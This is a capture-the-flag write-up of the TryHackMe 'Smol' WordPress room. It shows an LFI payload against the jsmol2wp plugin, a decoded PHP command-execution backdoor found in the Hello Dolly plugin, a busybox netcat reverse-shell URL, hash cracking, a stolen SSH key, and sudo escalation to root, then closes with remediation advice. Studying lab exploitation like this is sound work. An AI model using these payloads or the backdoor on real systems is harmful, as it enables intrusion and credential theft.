This challenge consists of taking advantage of two compromised WordPress plugins to gain arbitrary file read and RCE on the vulnerable host. With access to the vulnerable machine, the challenge becomes finding lateral movement opportunities to ultimately gain root access. 
## Overview

**Platform**: TryHackMe

**Category**: Web

**Difficulty**: Medium

**Vulnerabilities**: LFI / RCE 

**Techniques:** Credentail reuse, lateral movement

___

## Enumeration

The room description provides the following details:
* At the core of the challenge lies a WordPress website
* There is a publically known vulnerable plugin
* There is also a backdoored plugin

I began by adding the vulnerable system's IP to my VM's `/etc/hosts` file as `smol.thm`

### Nmap

```Shell
nmap smol.thm -v -p- -sV -T4
```

![](Attachments/Nmap-results.png)

The Nmap scan reveals that the vulnerable web application is running on port 80.

* Navigating `smol.thm` fails to load properly as the site expected the `www.smol.thm` subdomain, so I added  `www.smol.thm`  to `/etc/hosts` as well.

### Gobuster

I also ran a gobuster directory enumeration to see if there are any interesting directories:

```Shell
gobuster dir -u http://www.smol.thm/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/big.txt
```

The results reveal a wp-admin panel login page as well as wp-content, and wp-includes directories.

![](Attachments/Directories.png)

### WPScan

As the challenge revolves around a WordPress-based site, I also ran a WPScan.

#### Initial Scan

```Shell
wpscan --url http://www.smol.thm --enumerate
```

**Uploads Directory**

![](Attachments/Exposed-uploads-directory.png)

**Themes:**

![](Attachments/Theme.png)

**Users:**

![](Attachments/Users-1.png)

![](Attachments/Users-2.png)

#### Looking into the scan results

Navigating to `www.smol.thm/wp-content/uploads` reveals the directory listing:

![](Attachments/Uploads.png)

* The directories seem to be empty or lead to more empty directories. I did a bit of research and found out that both wysija and buddypress are wordpress plugins. However, after spending some time on these, they did not seem to lead anywhere.

#### Finding a Path

After being stuck for a while, I ended up using a hint provided by the creator of the room:

`One plugin gives you LFI, and another one RCE.`

I also reevaluated my initial WPScan and ran a separate plugin enumeration.

**Scanning for plugins with WPScan:**

```Shell
wpscan --url http://www.smol.thm/ --enumerate p
```

![](Attachments/WP-plugin.png)

A quick search reveals that version 1.07 of `jsmol2wp` has an unauthenticated SSRF vulnerability associated with it:
* [jsmol2wp SSRF]( https://wpscan.com/vulnerability/ad01dad9-12ff-404f-8718-9ebbd67bf611/)

____

## Gaining Access

###  WP Admin Panel

The link above provides a POC for using the jsmol2wp SSRF vulnerability:

```
http://localhost:8080/wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-config.php
```

**Adapting the POC to the challenge (arbitrary local file read):**

```
http://www.smol.thm/wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-config.php
```

The payload works and reveals the contents of the wp-config. The file contains a set of login credentials:

![](Attachments/wp-config.png)

I attempted logging into the admin wp-admin panel with the credentials:

Username: `wpuser`
Password: `kbLSF2Vop#lw3rjDZ629*Z%G`

![](Attachments/Admin-dashboard.png)

### Shell as www-data

Navigating to pages section on the admin panel reveals a `Webmaster Tasks!!!` page. The page contains a list of tasks and a reference to a plugin named `Hello Dolly`: 

![](Attachments/Webmaster.png)


A google search on the plugin reveals that it is used for displaying lyrics from Louis Armstrong's song Hello Dolly in the upper right corner of the admin dashboard. The plugin is also described as a common location for malicious actors to hide code. The code for the plugin can be found a file called `hello.php`.

![](Attachments/Hello-dolly.png)

Wpuser does not have direct access to view the plugins in use. However, the SSRF vulnerability from `jsmol2wp` can be leveraged to view the contents of `hello.php`:

**Payload to view hello.php**:

```
http://www.smol.thm/wp-content/plugins/jsmol2wp/php/jsmol.php?isform=true&call=getRawDataFromDatabase&query=php://filter/resource=../../../../wp-content/plugins/hello.php
```

In `hello.php` there is a function called `hello_dolly` which contains a base64 obfuscated string: 

![](Attachments/Encoded-string.png)

Decoding it reveals the following:

```
if (isset($_GET["\143\155\x64"])) { system($_GET["\143\x6d\144"]); }
```

Further decoding the hex and octal reveals:

```
if (isset($_GET["cmd"])) { system($_GET["cmd"]); }
```
* After a bit of searching, this essentially checks if `cmd` is present in the url. If it is, the PHP `system` function is used to execute the command on the host.

**Trying it out:**

```
http://www.smol.thm/wp-admin/index.php?cmd=id
```

![](Attachments/POC.png)


**Reverse Shell:**

After some trial and error, I found a reverse shell payload that worked. I used https://www.revshells.com/ to aid with payload generation.

```
http://www.smol.thm/wp-admin/index.php?cmd=busybox%20nc%20<MACHINEIP>%204444%20-e%20sh
```

![](Attachments/www-data.png)

**Upgradin the shell to be interactive:**

I have found this useful for several of the challenges I have solved: 
* [Upgrading shells to full TTY ](https://0xffsec.com/handbook/shells/full-tty/)
___

## Privilege Escalation

### SQL Database

With access to the database credentials (`wpadmin`), the SQL database can be inspected.

```Shell
mysql -u wpuser -p 


mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| sys                |
| wordpress          |
+--------------------+
5 rows in set (0.00 sec)


mysql> use wordpress;

Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed

mysql> show tables;

+---------------------------+
| Tables_in_wordpress       |
+---------------------------+
| wp_bp_activity            |
| wp_bp_activity_meta       |
| wp_bp_invitations         |
| wp_bp_messages_messages   |
| wp_bp_messages_meta       |
| wp_bp_messages_notices    |
| wp_bp_messages_recipients |
| wp_bp_notifications       |
| wp_bp_notifications_meta  |
| wp_bp_optouts             |
| wp_bp_xprofile_data       |
| wp_bp_xprofile_fields     |
| wp_bp_xprofile_groups     |
| wp_bp_xprofile_meta       |
| wp_commentmeta            |
| wp_comments               |
| wp_links                  |
| wp_options                |
| wp_postmeta               |
| wp_posts                  |
| wp_signups                |
| wp_term_relationships     |
| wp_term_taxonomy          |
| wp_termmeta               |
| wp_terms                  |
| wp_usermeta               |
| wp_users                  |
| wp_wysija_campaign        |
| wp_wysija_campaign_list   |
| wp_wysija_custom_field    |
| wp_wysija_email           |
| wp_wysija_email_user_stat |
| wp_wysija_email_user_url  |
| wp_wysija_form            |
| wp_wysija_list            |
| wp_wysija_queue           |
| wp_wysija_url             |
| wp_wysija_url_mail        |
| wp_wysija_user            |
| wp_wysija_user_field      |
| wp_wysija_user_history    |
| wp_wysija_user_list       |
+---------------------------+
42 rows in set (0.00 sec)

mysql> select * from wp_users;
+----+------------+-----------------------------------+---------------+--------------------+----------------------+----------------------+----------------------+-------------+-------------------------+
| ID | user_login | user_pass                          | user_nicename | user_email         | user_url             | user_registered      | user_activation_key  | user_status | display_name            |
+----+------------+-----------------------------------+---------------+--------------------+----------------------+----------------------+----------------------+-------------+-------------------------+
| 1  | admin      | $P$BH.CF15fzRj4li7nR19CHzZhPmhKdX.   | admin         | admin@smol.thm     | http://www.smol.thm  | 2023-08-16 06:58:30  |                      | 0           | admin                   |
| 2  | wpuser     | $PB$fZjtJpXL9gBwzNjLMTnTvBVh2Z1/E.   | wp            | wp@smol.thm        | http://smol.thm      | 2023-08-16 11:04:07  |                      | 0           | wordpress user          |
| 3  | think      | $P$BOb8/koi4nrmSPW85f5KzM5M/k2n0d/   | think         | josemlwdf@smol.thm | http://smol.thm      | 2023-08-16 15:01:02  |                      | 0           | Jose Mario Llado Marti  |
| 4  | gege       | $P$B1UHruCd/9bGD.TtVZULlxFrTsb3PX1   | gege          | gege@smol.thm      | http://smol.thm      | 2023-08-17 20:18:50  |                      | 0           | gege                    |
| 5  | diego      | $P$BWFBcbXdzGrsjnbc54Dr3Erff4JPwv1   | diego         | diego@local        | http://smol.thm      | 2023-08-17 20:19:15  |                      | 0           | diego                   |
| 6  | xavi       | $P$BB4zz2JEnM2H3WE2RHs3q18.1pvcql1   | xavi          | xavi@smol.thm      | http://smol.thm      | 2023-08-17 20:20:01  |                      | 0           | xavi                    |
+----+------------+-----------------------------------+---------------+--------------------+----------------------+----------------------+----------------------+-------------+-------------------------+
6 rows in set (0.00 sec)

```

### User Flag

With the usernames and password hashes in my possession, I ran the hashes through john. John found 1 match: sandiegocalifornia. The password belongs to the user diego.

Now the user flag can be claimed from diego's home directory:

![](Attachments/user-flag.png)


### Lateral Movement

#### Access as think

After looking around it the other user's home folders, I discovered that the user `think` had a .ssh directory which contained their private ssh key:

![](Attachments/think-ssh-dir.png)

![](Attachments/think-private-key.png)

I copied the key, changed the file permissions to meet the requirements, and was able to gain access as `think` via ssh:

```Shell
ssh -i id_rsa think@<machine_ip> 
```


#### Access as gege

In the home directory of the user gege, there is a zip file called `wordpress.old.zip`

![](Attachments/gege-wordpress-old-zip.png)

I was unable to access the file or transfer it over to my attacking machine while having access as think. 

After being stuck for a while, I ended up looking for help, and found out that it is possible to simply `su` to `gege` while having access as `think`.  [Explanation](https://jaxafed.github.io/posts/tryhackme-smol/#shell-as-gege) by jaxafed.

#### Access as xavi

Now with a shell as gege, I tried unzipping the file once more and discovered that it was password protected:

![](Attachments/password-protected-zip.png)

At this point I decided to transfer the file over to my attacking machine via HTTP server.

**On the vulnerable machine:**

```
python3 -m http.server 8080
```

**On the attacking machine:**

```
wget http://<MACHINE-IP>:8080/wordpress.old.zip
```

After some searching, I discovered that it is possible to extract the password hash from the zip file using zip2john. With the hash extracted, I tried cracking it with john and found the password: `hero_gege@hotmail.com`

With the file unzipped, the wordpress.old directory can now be browsed. 


The directory includes a presumably prior version of the wp-config file:

![](Attachments/old-wp-config.png)

Browsing the old config file reveals the password for the user xavi:

![](Attachments/xavi-credentials.png)

### Root Flag

With the credentials discovered in the old config file, I was able to `su` to the user `xavi`

The home directory of xavi is empty. 

Running `sudo -l `  reveals xavi can run all commands as sudo:

![](Attachments/sudo.png)

Using `sudo`, a shell with root privileges can be spawned:

```Shell
sudo /bin/sh
```

![](Attachments/root-access.png)

**Root Flag:**

![](Attachments/root-flag.png)

____

## Remediation

* Patch or remove the vulnerable jsmol2wp plugin.

* Audit all installed plugins for unexpected or modified code - the backdoored `Hello Dolly` plugin highlights the importance of file integrity monitoring.

* Enforce least privilege. For example, the web server user (`www-data`), should not be able to read other user's home directories. Additionally, while `xavi` being able to run all commands as sudo is convenient, it ultimately provided a simple escalation vector to `root`

* Enforce stronger, non-personal passwords.

* Do not leave old config backups (wordpress.old.zip) with live credentials sitting in a user-accessible directory. If they must exist, they should be stored off-host and encrypted. 

* Rotate all exposed credentials.

___

## Key Takeaways

* Automated scanners (WPScan's default enumeration) did not immediately reveal the vulnerable plugin. As the room description clearly referenced plugins (and the initial scan did not find any), I should have immediately run another scan for plugins to verify and save some time.

* The exploit chain here provides an excellent example of defence-in-depth failing on multiple layers. Each individual weakness on it's own would not have such a catastrophic outcome. However, together they led to full compromise.

* Lateral movement did not require any new exploit, simply patient enumeration of files and permissions.